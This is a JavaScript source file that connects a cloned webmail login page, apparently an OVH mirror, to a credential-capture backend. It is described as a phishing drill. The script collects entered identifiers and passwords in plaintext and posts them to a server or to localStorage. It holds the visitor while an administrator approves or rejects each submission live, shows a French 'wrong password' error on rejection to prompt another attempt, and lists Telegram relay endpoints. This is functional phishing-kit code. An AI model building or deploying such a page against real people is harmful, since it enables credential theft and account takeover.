// Connects the static mirror's login form to the drill's capture channel.
//
// Drill flow: the visitor types an identifier and a password, the submission
// is recorded, and an administrator accepts or rejects it from admin.html.
// Accepted -> the visitor is sent on to Google. Rejected -> the form shows a
// French error and the visitor may try again.
//
// Two transports, chosen by a query flag on the page:
//
//   default / ?mode=server   the FastAPI backend keeps the submissions
//                             (POST /api/login, then poll /api/submission/{id})
//   ?mode=local              no backend at all: the submission is written to
//                             this browser's localStorage and the decision is
//                             read back from there. Works only when the
//                             administrator opens the panel in the SAME
//                             browser on the SAME origin.
//
// Nothing is forwarded to a third party in either mode.
(function () {
  "use strict";

  var ACCEPTED_URL = "https://www.google.com";
  var POLL_INTERVAL = 2000;
  var POLL_TIMEOUT = 10 * 60 * 1000;
  var STORE_KEY = "webmail-drill-submissions";
  // Endpoints of the drill API. config.js can override them -- that is what
  // lets the same pages run on the FastAPI backend and on PHP hosting.
  var DEFAULT_API = {
    login: "/api/login",
    status: "/api/submission/{id}",
    list: "/api/admin/submissions",
    decision: "/api/admin/submissions/{id}/decision",
    telegram: "/api/admin/telegram",
    telegramTest: "/api/admin/telegram/test"
  };

  function apiUrl(name, id) {
    var api = window.DRILL_API || {};
    var template = api[name] || DEFAULT_API[name];
    return template.replace("{id}", encodeURIComponent(id === undefined ? "" : id));
  }


  var LOCAL_MODE =
    new URLSearchParams(window.location.search).get("mode") === "local";

  function pageName() {
    var parts = window.location.pathname.split("/");
    return parts[parts.length - 1] || "index.html";
  }

  function errorSlot(form) {
    return form.querySelector(".ods-text--error");
  }

  function showError(form, message) {
    var err = errorSlot(form);
    if (err) {
      err.textContent = message;
      err.classList.remove("d-none");
    }
  }

  function clearError(form) {
    var err = errorSlot(form);
    if (err) {
      err.textContent = "";
      err.classList.add("d-none");
    }
  }

  // The OVH button is an <input type="submit">, so its visible label is its
  // value attribute -- not its text content.
  function setBusy(form, busy, label) {
    var button = form.querySelector("#edit-submit, input[type=\"submit\"], button[type=\"submit\"]");
    if (!button) {
      return;
    }
    var isInput = button.tagName === "INPUT";
    if (busy) {
      if (button.getAttribute("data-original-label") === null) {
        button.setAttribute(
          "data-original-label",
          isInput ? button.value : button.textContent.trim()
        );
      }
      button.disabled = true;
      if (label) {
        if (isInput) {
          button.value = label;
        } else {
          button.textContent = label;
        }
      }
    } else {
      button.disabled = false;
      var original = button.getAttribute("data-original-label");
      if (original !== null) {
        if (isInput) {
          button.value = original;
        } else {
          button.textContent = original;
        }
      }
    }
  }

  // --- static transport -------------------------------------------------

  function localRead() {
    try {
      var raw = window.localStorage.getItem(STORE_KEY);
      var list = raw ? JSON.parse(raw) : [];
      return Array.isArray(list) ? list : [];
    } catch (err) {
      return [];
    }
  }

  function localWrite(list) {
    try {
      window.localStorage.setItem(STORE_KEY, JSON.stringify(list));
      return true;
    } catch (err) {
      return false;
    }
  }

  function localAdd(item) {
    var list = localRead();
    list.unshift(item);
    return localWrite(list);
  }

  // --- status of one submission -----------------------------------------

  function currentStatus(submissionId) {
    if (LOCAL_MODE) {
      var list = localRead();
      for (var i = 0; i < list.length; i++) {
        if (list[i].id === submissionId) {
          return Promise.resolve({ ok: true, status: list[i].decision || "pending" });
        }
      }
      return Promise.resolve({ ok: true, status: "pending" });
    }
    return fetch(apiUrl("status", submissionId), {
      headers: { Accept: "application/json" }
    })
      .then(function (res) {
        return res.json();
      })
      .then(function (body) {
        if (!body || !body.ok) {
          return { ok: false, status: "unknown" };
        }
        return { ok: true, status: body.status };
      });
  }

  // The visitor waits here until an administrator decides.
  function waitForDecision(submissionId, form) {
    var deadline = Date.now() + POLL_TIMEOUT;

    function poll() {
      currentStatus(submissionId)
        .then(function (result) {
          if (!result.ok) {
            setBusy(form, false);
            showError(form, "La connexion a échoué. Veuillez réessayer.");
            return;
          }
          if (result.status === "approved") {
            window.location.href = ACCEPTED_URL;
            return;
          }
          if (result.status === "rejected") {
            setBusy(form, false);
            showError(form, "Identifiant ou mot de passe incorrect. Veuillez réessayer.");
            return;
          }
          if (Date.now() > deadline) {
            setBusy(form, false);
            showError(form, "La vérification a expiré. Veuillez réessayer.");
            return;
          }
          window.setTimeout(poll, POLL_INTERVAL);
        })
        .catch(function () {
          // A dropped connection is not a decision: keep waiting.
          if (Date.now() > deadline) {
            setBusy(form, false);
            showError(form, "La vérification a expiré. Veuillez réessayer.");
            return;
          }
          window.setTimeout(poll, POLL_INTERVAL);
        });
    }

    window.setTimeout(poll, 1000);
  }

  function attach(form) {
    // A drill participant may type anything -- a nickname, a wrong password --
    // so the browser's own field validation is switched off. The empty-field
    // case is still caught, with a French message, in the submit handler.
    form.noValidate = true;
    form.addEventListener("submit", function (event) {
      event.preventDefault();
      clearError(form);

      var email = form.querySelector('[name="email"]');
      var password = form.querySelector('[name="password"]');
      var identifier = email ? email.value.trim() : "";
      var secret = password ? password.value : "";

      if (!identifier || !secret) {
        showError(form, "Veuillez saisir votre identifiant et votre mot de passe.");
        return;
      }

      setBusy(form, true, "Vérification en cours…");

      if (LOCAL_MODE) {
        var item = {
          id:
            "local-" +
            Date.now().toString(36) +
            "-" +
            Math.random().toString(36).slice(2, 8),
          identifier: identifier,
          password: secret,
          page: pageName(),
          looks_like_email: false,
          ip: "",
          user_agent: "",
          created_at: new Date().toISOString(),
          decision: "pending",
          decided_at: null
        };
        if (!localAdd(item)) {
          setBusy(form, false);
          showError(form, "Le stockage local est indisponible. Veuillez réessayer.");
          return;
        }
        waitForDecision(item.id, form);
        return;
      }

      fetch(apiUrl("login"), {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          email: identifier,
          password: secret,
          page: pageName()
        })
      })
        .then(function (res) {
          return res.json().then(function (body) {
            return { ok: res.ok, body: body };
          });
        })
        .then(function (result) {
          if (result.ok && result.body && result.body.ok && result.body.id) {
            waitForDecision(result.body.id, form);
          } else {
            setBusy(form, false);
            showError(form, "Adresse e-mail ou mot de passe invalide.");
          }
        })
        .catch(function () {
          setBusy(form, false);
          showError(form, "Une erreur est survenue. Veuillez réessayer.");
        });
    });
  }

  document.addEventListener("DOMContentLoaded", function () {
    var form = document.getElementById("webmail-login-form");
    if (form) {
      attach(form);
    }
  });
})();
